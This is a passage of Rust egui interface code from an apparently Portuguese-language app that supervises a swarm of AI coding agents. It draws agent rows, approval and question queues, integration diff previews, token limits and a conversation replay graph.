                let click = ui.interact(row_out.response.rect, Id::unique(("swarm-board-live", &id, name)), Sense::click());
                if click.on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(format!("Acompanhar @{name}")).clicked() {
                    acts.push(Act::Open(*agent_sid));
                }
            } else {
                ui.horizontal(|ui| {
                    let (dr, _) = ui.allocate_exact_size(Vec2::splat(10.0), Sense::hover());
                    ui.painter().circle_filled(dr.center(), 3.0, p.ink);
                    paint_pulse(ui, ui.painter(), dr.center(), 3.0, p.ink);
                    for (idx, (name, agent_sid, _, info)) in active_now.iter().take(3).enumerate() {
                        if idx > 0 {
                            ui.label(RichText::new("·").size(theme::FS_CAPTION).color(p.text3));
                        }
                        let tip = info.headline.as_deref().unwrap_or("Trabalhando");
                        if text_link(ui, &format!("@{name}"), theme::FS_SMALL, &p).on_hover_text(format!("{tip} — clicar abre a conversa")).clicked() {
                            acts.push(Act::Open(*agent_sid));
                        }
                    }
                    if active_now.len() > 3 {
                        ui.label(RichText::new(format!("+{}", active_now.len() - 3)).size(theme::FS_CAPTION).color(p.text3));
                    }
                });
            }
        }
        if open_summary {
            self.swarm_ui.tab = SwarmTab::Summary;
        }
        if let Some(n) = fold_toggle
            && !self.swarm_ui.notes_open.remove(&n)
        {
            self.swarm_ui.notes_open.insert(n);
        }
        self.swarm_ui.drawn_rows = drawn;
        self.swarm_ui.drawn_first = drawn_first;
        if let Some(t) = copied {
            self.toast_with(t, ToastIcon::Ok, None);
        }
    }

    // ---------- Agentes ----------

    fn swarm_agents(&mut self, ui: &mut Ui, e: &Engine, states: &HashMap<String, State>, pending: &[String], acts: &mut Vec<Act>) {
        let p = self.palette;
        search_box(ui, &p, &mut self.swarm_ui.agents_query, "Buscar agentes", ui.available_width());
        ui.add_space(theme::SPACE_M);
        let q = self.swarm_ui.agents_query.trim().to_lowercase();
        let hit = |m: &crate::swarm::roster::Member| q.is_empty() || m.spec.name.contains(&q) || m.spec.role_line.to_lowercase().contains(&q) || role_label(m.spec.role).contains(&q);
        let state = |name: &str| states.get(name).copied().unwrap_or(State::Removed);
        let members: Vec<&crate::swarm::roster::Member> = e.roster.members.iter().filter(|m| hit(m)).collect();
        if members.is_empty() {
            if empty_state(ui, &p, "◇", "Nenhum agente com esse nome.", Some("Limpar a busca")) {
                self.swarm_ui.agents_query.clear();
            }
            return;
        }
        let coordinator: Vec<&crate::swarm::roster::Member> = members.iter().copied().filter(|m| m.spec.name == COORDINATOR && !m.removed).collect();
        let rest = |want: &dyn Fn(State) -> bool| -> Vec<&crate::swarm::roster::Member> { members.iter().copied().filter(|m| m.spec.name != COORDINATOR || m.removed).filter(|m| want(state(&m.spec.name))).collect() };
        let working = rest(&|s| matches!(s, State::Working | State::NeedsYou | State::Stuck));
        let waiting = rest(&|s| matches!(s, State::Waiting | State::Paused));
        let removed = rest(&|s| s == State::Removed);
        let models = Host::models(self, e.meta.project_id);
        // Quem já tem o pedido na fila acima das abas não o repete na própria linha.
        let queued = &pending[..pending.len().min(QUEUE_SHOWN)];
        let out = egui::ScrollArea::vertical().id_salt(("swarm-agents", e.id())).auto_shrink([false, false]).show(ui, |ui| {
            ui.set_width(ui.available_width() - SCROLL_GUTTER);
            for m in &coordinator {
                self.swarm_agent_row(ui, e, m, state(&m.spec.name), &models, queued, acts);
            }
            for (label, list) in [("Trabalhando", &working), ("Esperando", &waiting)] {
                if list.is_empty() {
                    continue;
                }
                ui.add_space(theme::SPACE_S);
                group_label(ui, &p, label, list.len(), None);
                for m in list {
                    self.swarm_agent_row(ui, e, m, state(&m.spec.name), &models, queued, acts);
                }
            }
            if !removed.is_empty() {
                ui.add_space(theme::SPACE_S);
                // Procurando por nome, os removidos aparecem sem precisar abrir o grupo.
                let open = self.swarm_ui.show_removed || !q.is_empty();
                if group_label(ui, &p, "Removidos", removed.len(), Some(open)) {
                    self.swarm_ui.show_removed = !self.swarm_ui.show_removed;
                }
                if open {
                    for m in &removed {
                        self.swarm_agent_row(ui, e, m, State::Removed, &models, queued, acts);
                    }
                }
            }
            ui.add_space(theme::SPACE_M);
        });
        scroll_fades(ui, &out, p.sidebar);
    }

    fn swarm_agent_row(&mut self, ui: &mut Ui, e: &Engine, m: &crate::swarm::roster::Member, state: State, models: &[String], queued: &[String], acts: &mut Vec<Act>) {
        let p = self.palette;
        let name = &m.spec.name;
        let sid = m.spec.session_id;
        let session = self.store.session(sid);
        let gone = session.is_none();
        let selected = self.store.selected_session == Some(sid);
        let model = session.and_then(|s| s.model_override.clone()).filter(|x| !x.is_empty()).unwrap_or_else(|| if m.spec.model.is_empty() { "modelo padrão".to_string() } else { m.spec.model.clone() });
        let live_info = self.swarm_live_info(sid);
        let ask = self.asks.get(&sid).filter(|_| !queued.contains(name)).map(|a| (a.kind, a.text.clone()));
        let land = m.land.as_ref().filter(|(s, _)| *s == LandState::Asked && !m.removed).map(|(_, d)| d.clone());
        let last = (m.last_post_n > 0).then(|| e.entries.binary_search_by_key(&m.last_post_n, |x| x.n).ok().map(|i| e.entries[i].at_ms)).flatten();
        let owns = m.spec.workspace != Workspace::Same;
        let removed = state == State::Removed;
        // Linha plana: sem cartão; só quem está aberto na tela principal ganha fundo.
        let out = egui::Frame::new()
            .fill(if selected { p.hover } else { Color32::TRANSPARENT })
            .corner_radius(CornerRadius::same(theme::ROW_RADIUS))
            .inner_margin(Margin::symmetric(theme::SPACE_M as i8, theme::SPACE_S as i8))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.horizontal(|ui| {
                    let (r, pr) = ui.allocate_exact_size(Vec2::splat(AGENT_PLATE), if gone { Sense::hover() } else { Sense::click() });
                    paint_plate(ui.painter(), r, name, &p, Some(state), p.sidebar);
                    if state == State::Working {
                        paint_pulse(ui, ui.painter(), r.right_bottom() - Vec2::splat(2.5), 3.6, state_color(state, &p));
                    }
                    if !gone && pr.on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(format!("Abrir a conversa de @{name}")).clicked() {
                        acts.push(Act::Open(sid));
                    }
                    ui.vertical(|ui| {
                        ui.spacing_mut().item_spacing.y = theme::SPACE_XXS;
                        ui.horizontal(|ui| {
                            let name_resp = ui.add(egui::Label::new(RichText::new(format!("@{name}")).font(theme::medium(theme::FS_UI)).color(if removed { p.text3 } else { p.ink })).sense(Sense::click()));
                            if !gone && name_resp.on_hover_cursor(egui::CursorIcon::PointingHand).on_hover_text(format!("Abrir a conversa de @{name}")).clicked() {
                                acts.push(Act::Open(sid));
                            }
                            ui.label(RichText::new(role_label(m.spec.role)).size(theme::FS_CAPTION).color(p.text3));
                            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                                let dots = icon_button(ui, "⋯", "Opções do agente", &p);
                                egui::Popup::menu(&dots).show(|ui| {
                                    ui.set_width(ACTION_MENU_W);
                                    if !gone && menu_item(ui, &p, "↗", "Abrir a conversa", "").clicked() {
                                        acts.push(Act::Open(sid));
                                    }
                                    if menu_item(ui, &p, "⌕", "Ver os posts no Quadro", "").clicked() {
                                        acts.push(Act::Filter(name.clone()));
                                    }
                                    if removed {
                                        return;
                                    }
                                    if !models.is_empty() {
                                        menu_rule(ui, &p);
                                        for x in models {
                                            let title = format!("Usar {x}");
                                            if (MenuRow { lead: Some(("cpu", p.text2)), title: &title, selected: *x == model, ..MenuRow::default() }).show(ui, &p).clicked() && *x != model {
                                                acts.push(Act::Model(name.clone(), x.clone()));
                                            }
                                        }
                                    }
                                    menu_rule(ui, &p);
                                    if owns && menu_item(ui, &p, "⇄", "Integrar o trabalho na sua pasta", "").clicked() {
                                        acts.push(Act::Land(name.clone()));
                                    }
                                    if state == State::Working && menu_item(ui, &p, "✕", "Parar o turno de agora", "").clicked() {
                                        acts.push(Act::Stop(sid));
                                    }
                                    if name != COORDINATOR && menu_danger(ui, &p, "🗑", "Remover do swarm").clicked() {
                                        acts.push(Act::Remove(name.clone()));
                                    }
                                });
                                ui.add(egui::Label::new(RichText::new(&model).size(theme::FS_CAPTION).color(p.text3)).truncate());
                            });
                        });
                        if !m.spec.role_line.is_empty() {
                            ui.add(egui::Label::new(RichText::new(&m.spec.role_line).size(theme::FS_SMALL).color(p.text2)).wrap());
                        }
                        // Só o estado e o tempo (do turno de agora ou do último post); o resto fica na dica.
                        let mut line = egui::text::LayoutJob::default();
                        let small = |c: Color32| egui::TextFormat::simple(FontId::proportional(theme::FS_SMALL), c);
                        let word = if gone && removed { "Removido, sessão apagada" } else { state_label(state) };
                        line.append(word, 0.0, small(state_color(state, &p)));
                        if let Some(when) = live_info.elapsed.clone().or_else(|| last.map(|at| store::relative_time(at, store::now_ms()))) {
                            line.append(&format!(" · {when}"), 0.0, small(p.text3));
                        }
                        ui.add(egui::Label::new(line).truncate()).on_hover_ui(|ui| {
                            let mut facts: Vec<String> = Vec::new();
                            if live_info.tokens > 0 {
                                facts.push(fmt_tokens(live_info.tokens).to_string());
                            }
                            facts.push(if m.posts == 0 { "sem posts".to_string() } else { format!("último post #{}", m.last_post_n) });
                            if owns && !removed {
                                facts.push("pasta própria".to_string());
                            }
                            facts.extend(m.spec.channels.iter().map(|c| format!("#{c}")));
                            ui.label(facts.join(" · "));
                        });
                    });
                });
                // Streaming ao vivo limpo (fio vertical sutil à esquerda, sem caixa aninhada).
                if state == State::Working
                    && (live_info.headline.is_some() || live_info.preview.is_some())
                {
                    ui.add_space(theme::SPACE_S);
                    let stream_out = ui.horizontal(|ui| {
                        // Na coluna do texto, depois da placa.
                        ui.add_space(AGENT_PLATE + ui.spacing().item_spacing.x);
                        ui.vertical(|ui| {
                            ui.spacing_mut().item_spacing.y = 2.0;
                            if let Some(head) = &live_info.headline {
                                ui.add(egui::Label::new(RichText::new(head).size(theme::FS_CAPTION).color(p.ink)).truncate());
                            }
                            if let Some(prev) = &live_info.preview {
                                let font = if live_info.is_code { FontId::monospace(theme::MONO_SMALL) } else { FontId::proportional(theme::FS_CAPTION) };
                                ui.add(egui::Label::new(RichText::new(prev).font(font).color(p.text3)).truncate());
                            }
                        });
                    });
                    let sr = stream_out.response.rect;
                    ui.painter().vline(sr.left() + AGENT_PLATE, sr.y_range(), Stroke::new(1.5, p.border_strong));
                }
                if let Some((kind, text)) = &ask {
                    ui.add_space(theme::SPACE_S);
                    let title = if *kind == AskKind::Approval { "Pede permissão" } else { "Pergunta a você" };
                    ui.label(RichText::new(title).font(theme::medium(theme::FS_SMALL)).color(p.ink));
                    let body = if *kind == AskKind::Approval { RichText::new(agent::clip(text, ASK_SHOWN_MAX)).font(FontId::monospace(theme::MONO)) } else { RichText::new(agent::clip(text, ASK_SHOWN_MAX)).size(theme::FS_SMALL) };
                    ui.add(egui::Label::new(body.color(p.ink)).wrap());
                    // Só se permite daqui o que está inteiro na tela: um pedido cortado é lido na conversa.
                    let whole = fits_whole(text);
                    if *kind == AskKind::Approval && !whole {
                        ui.label(RichText::new("O pedido não cabe aqui. Abra a conversa para ler inteiro antes de permitir.").size(theme::FS_SMALL).color(p.text2));
                    }
                    ui.add_space(theme::SPACE_XS);
                    ui.horizontal(|ui| {
                        if *kind == AskKind::Approval {
                            if whole && Btn::new("Permitir", Kind::Primary).small().show(ui, &p).clicked() {
                                acts.push(Act::Ask(sid, true));
                            }
                            if Btn::new("Recusar", Kind::Secondary).small().show(ui, &p).clicked() {
                                acts.push(Act::Ask(sid, false));
                            }
                            if Btn::new("Abrir a conversa", if whole { Kind::Ghost } else { Kind::Primary }).small().show(ui, &p).clicked() {
                                acts.push(Act::Open(sid));
                            }
                        } else if Btn::new("Responder", Kind::Primary).small().show(ui, &p).on_hover_text("Abre a conversa deste agente, com a pergunta").clicked() {
                            acts.push(Act::Open(sid));
                        }
                    });
                }
                if let Some(what) = &land {
                    ui.add_space(theme::SPACE_S);
                    ui.label(RichText::new("Integrar o trabalho na sua pasta?").font(theme::medium(theme::FS_SMALL)).color(p.ink));
                    ui.add(egui::Label::new(RichText::new(what).size(theme::FS_SMALL).color(p.text2)).wrap());
                    self.swarm_land_preview(ui, sid, &m.land_head);
                    ui.add_space(theme::SPACE_XS);
                    ui.horizontal(|ui| {
                        if Btn::new("Integrar", Kind::Primary).small().show(ui, &p).clicked() {
                            acts.push(Act::LandAnswer(name.clone(), true));
                        }
                        if Btn::new("Recusar", Kind::Secondary).small().show(ui, &p).clicked() {
                            acts.push(Act::LandAnswer(name.clone(), false));
                        }
                    });
                }
                if state == State::Stuck {
                    ui.add_space(theme::SPACE_XS);
                    ui.add(egui::Label::new(RichText::new("Sem dar sinal há um bom tempo. Abra a conversa para ver onde parou, ou pare o turno pelo menu.").size(theme::FS_SMALL).color(p.danger)).wrap());
                }
            });
        out.response.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Group, true, format!("@{name}, {}, {}", role_label(m.spec.role), state_label(state))));
        if self.swarm_ui.scroll_to.as_ref() == Some(name) {
            ui.scroll_to_rect(out.response.rect, Some(Align::Center));
            self.swarm_ui.scroll_to = None;
        }
        ui.add_space(theme::SPACE_XXS);
    }

    /// Cartão de concluído, no topo do Quadro: o que o coordenador disse por último, quanto
    /// custou e levou, o que ainda falta integrar, e arquivar as sessões.
    fn swarm_done_card(&mut self, ui: &mut Ui, e: &Engine, acts: &mut Vec<Act>) {
        let p = self.palette;
        let id = e.id().to_string();
        let head = e.roster.head;
        if self.swarm_ui.done_left.as_ref().is_none_or(|(s, h, _)| *s != id || *h != head) {
            let left: Vec<String> = e
                .roster
                .active()
                .filter(|m| m.spec.workspace != Workspace::Same)
                .filter(|m| Host::work_pending(self, m.spec.session_id).is_ok_and(|w| !w.is_empty()))
                .map(|m| m.spec.name.clone())
                .collect();
            self.swarm_ui.done_left = Some((id.clone(), head, left.into()));
        }
        let left = self.swarm_ui.done_left.as_ref().map(|x| x.2.clone()).unwrap_or_else(|| Rc::from(Vec::new()));
        let done_n = e.roster.done_n;
        let last = e.entries.iter().rev().filter(|x| x.n <= done_n).find(|x| x.kind == LineKind::Post && x.from == COORDINATOR);
        let took = e.entries.iter().find(|x| x.n == done_n).map(|x| x.at_ms.saturating_sub(e.meta.created_ms));
        let spent = format!("{} tokens", agent::int_br(e.tokens(self)));
        let mut hide = false;
        egui::Frame::new()
            .fill(p.surface)
            .stroke(Stroke::new(1.0, p.border))
            .corner_radius(CornerRadius::same(theme::CARD_RADIUS))
            .inner_margin(theme::CARD_PAD)
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.horizontal(|ui| {
                    ui.label(RichText::new("Trabalho concluído").font(theme::medium(theme::FS_UI)).color(p.ink));
                    let mut facts = vec![spent.clone(), plural(e.roster.members.len(), "agente", "agentes")];
                    if let Some(ms) = took {
                        facts.insert(0, view::span_text(ms));
                    }
                    ui.label(tabular(ui, &facts.join(" · "), theme::FS_SMALL, p.text3));
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if icon_button(ui, "✕", "Esconder este cartão", &p).clicked() {
                            hide = true;
                        }
                    });
                });
                if let Some(x) = last {
                    ui.add_space(theme::SPACE_XS);
                    ui.add(egui::Label::new(RichText::new(agent::clip(&x.text, 600)).size(theme::FS_SMALL).color(p.text2)).wrap());
                }
                if !left.is_empty() {
                    ui.add_space(theme::SPACE_S);
                    let names: Vec<String> = left.iter().map(|n| format!("@{n}")).collect();
                    ui.label(RichText::new(format!("Ainda não integrado: {}. Integre pela aba Agentes antes de arquivar, ou o trabalho fica só na pasta própria de cada um.", names.join(", "))).size(theme::FS_SMALL).color(p.warning));
                }
                ui.add_space(theme::SPACE_M);
                ui.horizontal(|ui| {
                    if e.roster.members.iter().any(|m| m.spec.role == Role::Narrator) && Btn::new("Ver o resumo", Kind::Secondary).small().show(ui, &p).clicked() {
                        self.swarm_ui.tab = SwarmTab::Summary;
                    }
                    if !left.is_empty() && Btn::new("Ir para Agentes", Kind::Secondary).small().show(ui, &p).clicked() {
                        self.swarm_ui.scroll_to = left.first().cloned();
                        self.swarm_ui.tab = SwarmTab::Agents;
                    }
                    if Btn::new("Arquivar as sessões", Kind::Ghost).small().show(ui, &p).on_hover_text("Tira as sessões do swarm da barra lateral; nada é apagado").clicked() {
                        acts.push(Act::Archive);
                    }
                });
            });
        if hide {
            self.swarm_ui.done_hidden = true;
        }
        ui.add_space(theme::SPACE_M);
    }

    /// Fila "Precisa de você", acima das abas: cada pedido numa linha, com a resposta ali mesmo
    /// quando ela cabe (permissão curta, pergunta, integração a conferir).
    fn swarm_queue(&mut self, ui: &mut Ui, e: &Engine, pending: &[String], acts: &mut Vec<Act>) {
        if pending.is_empty() {
            return;
        }
        let p = self.palette;
        let mut go_to: Option<String> = None;
        let out = egui::Frame::new()
            // Pedidos pendentes: superfície neutra com borda firme; a cor fica só no ícone.
            .fill(p.surface)
            .stroke(Stroke::new(1.0, p.border_strong))
            .corner_radius(CornerRadius::same(theme::CARD_RADIUS))
            .inner_margin(theme::CARD_PAD)
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.horizontal(|ui| {
                    // O ícone ocupa o seu lugar na linha: fica centrado com o texto, não no alto dela.
                    ui.spacing_mut().item_spacing.x = 6.0;
                    let (icon, _) = ui.allocate_exact_size(Vec2::splat(14.0), Sense::hover());
                    paint_icon(ui.painter(), icon.center(), "alert", 13.0, p.text2);
                    ui.label(RichText::new(format!("Precisa de você · {}", plural(pending.len(), "pedido", "pedidos"))).font(theme::medium(theme::FS_SMALL)).color(p.ink));
                });
                for name in pending.iter().take(QUEUE_SHOWN) {
                    let Some(m) = e.roster.get(name) else { continue };
                    let sid = m.spec.session_id;
                    let ask = self.asks.get(&sid).map(|a| (a.kind, a.text.clone()));
                    // Pedido novo entra esmaecendo (cada pedido é um só: o id dele ou o commit).
                    let which = self.asks.get(&sid).map_or_else(|| m.land_head.clone(), |a| a.id.clone());
                    let enter = appear(ui, Id::unique(("swarm-queue", e.id(), name, which)), theme::MOTION_PAGE);
                    ui.add_space(theme::SPACE_XS);
                    ui.horizontal(|ui| {
                        ui.multiply_opacity(enter);
                        let (r, _) = ui.allocate_exact_size(Vec2::splat(20.0), Sense::hover());
                        paint_plate(ui.painter(), r, name, &p, None, p.raised);
                        let (what, full_what) = match &ask {
                            Some((AskKind::Approval, t)) => (
                                format!("@{name} pede permissão: {}", agent::clip(t.lines().next().unwrap_or(""), 120)),
                                format!("@{name} pede permissão:\n{}", agent::clip(t, ASK_SHOWN_MAX)),
                            ),
                            Some((_, t)) => (
                                format!("@{name} pergunta: {}", agent::clip(t.lines().next().unwrap_or(""), 120)),
                                format!("@{name} pergunta:\n{}", agent::clip(t, ASK_SHOWN_MAX)),
                            ),
                            None => {
                                let msg = format!("@{name} quer integrar o trabalho na sua pasta");
                                (msg.clone(), msg)
                            }
                        };
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            match &ask {
                                Some((AskKind::Approval, t)) if fits_whole(t) => {
                                    if Btn::new("Recusar", Kind::Secondary).small().show(ui, &p).clicked() {
                                        acts.push(Act::Ask(sid, false));
                                    }
                                    if Btn::new("Permitir", Kind::Primary).small().show(ui, &p).on_hover_text(agent::clip(t, ASK_SHOWN_MAX)).clicked() {
                                        acts.push(Act::Ask(sid, true));
                                    }
                                }
                                Some((AskKind::Approval, _)) => {
                                    if Btn::new("Abrir a conversa", Kind::Primary).small().show(ui, &p).on_hover_text("O pedido é longo: leia inteiro antes de permitir").clicked() {
                                        acts.push(Act::Open(sid));
                                    }
                                }
                                Some(_) => {
                                    if Btn::new("Responder", Kind::Primary).small().show(ui, &p).clicked() {
                                        acts.push(Act::Open(sid));
                                    }
                                }
                                None => {
                                    if Btn::new("Ver o que entra", Kind::Secondary).small().show(ui, &p).clicked() {
                                        go_to = Some(name.clone());
                                    }
                                }
                            }
                            ui.with_layout(Layout::left_to_right(Align::Center), |ui| {
                                ui.add(egui::Label::new(RichText::new(&what).size(theme::FS_SMALL).color(p.text2)).truncate()).on_hover_text(&full_what);
                            });
                        });
                    });
                }
                if pending.len() > QUEUE_SHOWN && text_link(ui, &format!("e mais {} na aba Agentes", pending.len() - QUEUE_SHOWN), theme::FS_SMALL, &p).clicked() {
                    go_to = pending.get(QUEUE_SHOWN).cloned();
                }
            });
        out.response.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Group, true, format!("Precisa de você, {}", plural(pending.len(), "pedido", "pedidos"))));
        if let Some(name) = go_to {
            self.swarm_ui.scroll_to = Some(name);
            self.swarm_ui.tab = SwarmTab::Agents;
        }
        ui.add_space(theme::SPACE_M);
    }

    /// Menu dos limites: o teto de tokens e o máximo de agentes.
    fn swarm_limits_menu(&mut self, ui: &mut Ui, e: &Engine, acts: &mut Vec<Act>) {
        let p = self.palette;
        let b = icon_button(ui, "⚙", "Limites e dados do swarm", &p);
        let mut open = false;
        egui::Popup::menu(&b).close_behavior(egui::PopupCloseBehavior::CloseOnClickOutside).show(|ui| {
            open = true;
            ui.set_width(260.0);
            let draft = self.swarm_ui.limits.get_or_insert_with(|| limits_draft(e));
            ui.label(RichText::new("Limites do swarm").font(theme::medium(theme::FS_UI)).color(p.ink));
            field_label(ui, "Teto em milhões de tokens", &p);
            text_field(ui, &mut draft[0], "vazio: sem teto");
            field_label(ui, "Máximo de agentes ativos", &p);
            text_field(ui, &mut draft[1], "");
            ui.add_space(theme::SPACE_XS);
            let spent = format!("Gasto até agora: {} tokens.", agent::int_br(e.tokens(self)));
            ui.label(RichText::new(spent).size(theme::FS_SMALL).color(p.text3));
            ui.add_space(theme::SPACE_M);
            let draft = self.swarm_ui.limits.clone().unwrap_or_default();
            if Btn::new("Salvar", Kind::Primary).small().show(ui, &p).clicked() {
                match parse_limits(&draft[0], &draft[1]) {
                    Ok((tokens, max)) => acts.push(Act::Limits(tokens, max)),
                    Err(t) => self.toast_with(t, ToastIcon::Error, None),
                }
            }
            // Ferramenta de conferência, não uma aba do dia a dia.
            ui.add_space(theme::SPACE_S);
            menu_rule(ui, &p);
            ui.add_space(theme::SPACE_XXS);
            if (MenuRow { lead: Some(("📄", p.text2)), title: "Dados brutos", desc: "O quadro e o registro em JSON", ..MenuRow::default() }).show(ui, &p).clicked() {
                self.swarm_ui.tab = SwarmTab::Data;
                ui.close();
            }
        });
        // Fechou sem salvar: a próxima abertura parte do que está valendo.
        if !open {
            self.swarm_ui.limits = None;
        }
    }

    /// O que vai entrar no seu checkout ao integrar: a soma das linhas e, aberta, a lista de
    /// arquivos. Calculada uma vez por pedido (o commit não muda enquanto o pedido espera).
    pub(super) fn swarm_land_preview(&mut self, ui: &mut Ui, sid: u64, head: &str) {
        let p = self.palette;
        // Pedido de antes de o app guardar o commit: não há o que comparar.
        if head.is_empty() {
            return;
        }
        let key = (sid, head.to_string());
        if !self.swarm_ui.diffs.contains_key(&key) {
            let stat = match self.store.session(sid).and_then(|s| s.work.as_ref()) {
                Some(w) => crate::swarm::worktree::diffstat(w, head),
                None => Err("sem pasta própria".into()),
            };
            self.swarm_ui.diffs.insert(key.clone(), stat);
        }
        let files = match &self.swarm_ui.diffs[&key] {
            Ok((files, total)) => (files, *total),
            Err(err) => {
                ui.label(RichText::new(format!("Não consegui ver o que muda: {err}.")).size(theme::FS_SMALL).color(p.text2));
                return;
            }
        };
        let (files, total) = files;
        if total == 0 {
            ui.label(RichText::new("Nenhum arquivo muda.").size(theme::FS_SMALL).color(p.text2));
            return;
        }
        let (add, del, rest) = diff_total(files, total);
        let open = self.swarm_ui.diff_open.contains(&sid);
        ui.add_space(theme::SPACE_XXS);
        ui.horizontal(|ui| {
            ui.spacing_mut().item_spacing.x = 6.0;
            let mono = |t: String, c: Color32| RichText::new(t).font(FontId::monospace(theme::MONO_SMALL)).color(c);
            ui.label(mono(format!("+{add}"), p.success));
            ui.label(mono(format!("\u{2212}{del}"), p.danger));
            ui.label(RichText::new(&rest).size(theme::FS_SMALL).color(p.text2));
            if text_link(ui, if open { "Esconder os arquivos" } else { "Ver os arquivos" }, theme::FS_SMALL, &p).clicked() {
                if open {
                    self.swarm_ui.diff_open.remove(&sid);
                } else {
                    self.swarm_ui.diff_open.insert(sid);
                }
            }
        });
        if !open {
            return;
        }
        egui::Frame::new().fill(p.surface).stroke(Stroke::new(1.0, p.border)).corner_radius(CornerRadius::same(theme::BLOCK_RADIUS)).inner_margin(theme::CARD_PAD).show(ui, |ui| {
            ui.set_width(ui.available_width());
            let out = egui::ScrollArea::vertical().id_salt(("swarm-diff", sid)).max_height(220.0).show(ui, |ui| {
                for f in files {
                    ui.horizontal(|ui| {
                        ui.spacing_mut().item_spacing.x = 6.0;
                        let mono = |t: String, c: Color32| RichText::new(t).font(FontId::monospace(theme::MONO_SMALL)).color(c);
                        match (f.added, f.removed) {
                            (Some(a), Some(r)) => {
                                ui.add_sized([44.0, 16.0], egui::Label::new(mono(format!("+{a}"), p.success)));
                                ui.add_sized([44.0, 16.0], egui::Label::new(mono(format!("\u{2212}{r}"), p.danger)));
                            }
                            _ => {
                                ui.add_sized([94.0, 16.0], egui::Label::new(mono("binário".into(), p.text3)));
                            }
                        }
                        ui.add(egui::Label::new(mono(f.path.clone(), p.ink)).truncate()).on_hover_text(&f.path);
                    });
                }
                if total > files.len() {
                    ui.label(RichText::new(format!("e mais {}", plural(total - files.len(), "arquivo", "arquivos"))).size(theme::FS_SMALL).color(p.text3));
                }
            });
            scroll_fades(ui, &out, p.surface);
        });
    }

    // ---------- Grafo ----------

    fn swarm_graph(&mut self, ui: &mut Ui, e: &Engine, states: &HashMap<String, State>, acts: &mut Vec<Act>) {
        let p = self.palette;
        let id = e.id().to_string();
        let head = e.roster.head;
        let st = &mut self.swarm_ui;
        if st.points.as_ref().is_none_or(|(s, h, _)| *s != id || *h != head) {
            st.points = Some((id.clone(), head, view::replay_points(&e.entries).into()));
            // O quadro recomeçou ou encolheu: o replay não aponta para fora dele.
            if st.replay.as_ref().is_some_and(|r| st.points.as_ref().is_some_and(|x| r.i >= x.2.len())) {
                st.replay = None;
            }
        }
        let points: Rc<[u64]> = st.points.as_ref().map(|x| x.2.clone()).unwrap_or_else(|| Rc::from(Vec::new()));
        let len = points.len();
        if len == 0 {
            st.replay = None;
        }
        let now = ui.input(|i| i.time);
        // Tocando: passa ao próximo post na hora marcada e para no último.
        if let Some(r) = &mut st.replay
            && r.playing
        {
            if now >= r.due {
                if r.i + 1 < len {
                    r.i += 1;
                    r.due = now + view::replay_delay_ms(&e.entries, &points, r.i, st.uniform, st.speed) as f64 / 1000.0;
                }
                if r.i + 1 >= len {
                    r.playing = false;
                }
            }
            if r.playing {
                ui.ctx().request_repaint_after(Duration::from_secs_f64((r.due - now).max(0.016)));
            }
        }
        let cur = st.replay.as_ref().map_or(len.saturating_sub(1), |r| r.i);
        let playing = st.replay.as_ref().is_some_and(|r| r.playing);
        let live = st.replay.is_none();
        let mut go: Option<Option<Replay>> = None;
        ui.horizontal(|ui| {
            ui.spacing_mut().item_spacing.x = 2.0;
            let any = len > 1;
            if transport(ui, &p, Transport::Start, "Voltar ao primeiro post", any && cur > 0).clicked() {
                go = Some(Some(Replay { i: 0, playing: false, due: 0.0 }));
            }
            if transport(ui, &p, Transport::Prev, "Post anterior", any && cur > 0).clicked() {
                go = Some(Some(Replay { i: cur.saturating_sub(1), playing: false, due: 0.0 }));
            }
            if playing {
                if transport(ui, &p, Transport::Pause, "Pausar", true).clicked() {
                    go = Some(Some(Replay { i: cur, playing: false, due: 0.0 }));
                }
            } else if transport(ui, &p, Transport::Play, "Tocar a conversa desde aqui", any).clicked() {
                // Do fim (ou ao vivo), tocar recomeça do primeiro post.
                let i = if cur + 1 >= len { 0 } else { cur };
                go = Some(Some(Replay { i, playing: true, due: now + view::replay_delay_ms(&e.entries, &points, i, st.uniform, st.speed) as f64 / 1000.0 }));
            }
            if transport(ui, &p, Transport::Next, "Próximo post", any && cur + 1 < len).clicked() {
                go = Some(Some(Replay { i: (cur + 1).min(len - 1), playing: false, due: 0.0 }));
            }
            ui.add_space(theme::SPACE_S);
            let chip_w = 74.0 + theme::ICON_BUTTON + 16.0;
            let mut v = cur;
            ui.spacing_mut().slider_width = (ui.available_width() - chip_w).max(60.0);
            let slider = ui.add_enabled(any, egui::Slider::new(&mut v, 0..=len.saturating_sub(1)).show_value(false));
            slider.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Slider, any, "Posição no replay"));
            if slider.changed() && v != cur {
                go = Some(Some(Replay { i: v, playing: false, due: 0.0 }));
            }
            ui.add_space(theme::SPACE_S);
            if filter_chip(ui, "Ao vivo", live, &p).on_hover_text("Mostrar o quadro como está agora").clicked() {
                go = Some(None);
            }
            let opts = icon_button(ui, "⚌", "Opções do grafo", &p);
            egui::Popup::menu(&opts).close_behavior(egui::PopupCloseBehavior::CloseOnClickOutside).show(|ui| {
                ui.set_width(ACTION_MENU_W);
                if (MenuRow { title: "Esconder quem não participou", selected: st.hide_idle, ..MenuRow::default() }).show(ui, &p).clicked() {
                    st.hide_idle = !st.hide_idle;
                }
                if (MenuRow { title: "Desenhar as chamadas por @all", selected: st.draw_all, ..MenuRow::default() }).show(ui, &p).clicked() {
                    st.draw_all = !st.draw_all;
                }
                if (MenuRow { title: "Replay no ritmo real dos posts", selected: !st.uniform, ..MenuRow::default() }).show(ui, &p).clicked() {
                    st.uniform = !st.uniform;
                }
                menu_rule(ui, &p);
                for (speed, label) in SPEEDS {
                    let title = format!("Velocidade {label}");
                    if (MenuRow { title: &title, selected: st.speed == speed, ..MenuRow::default() }).show(ui, &p).clicked() {
                        st.speed = speed;
                    }
                }
            });
        });
        if let Some(r) = go {
            // No último post sem tocar, o replay é o próprio "ao vivo".
            st.replay = r.filter(|r| r.playing || r.i + 1 < len);
        }
        let cur = st.replay.as_ref().map_or(len.saturating_sub(1), |r| r.i);
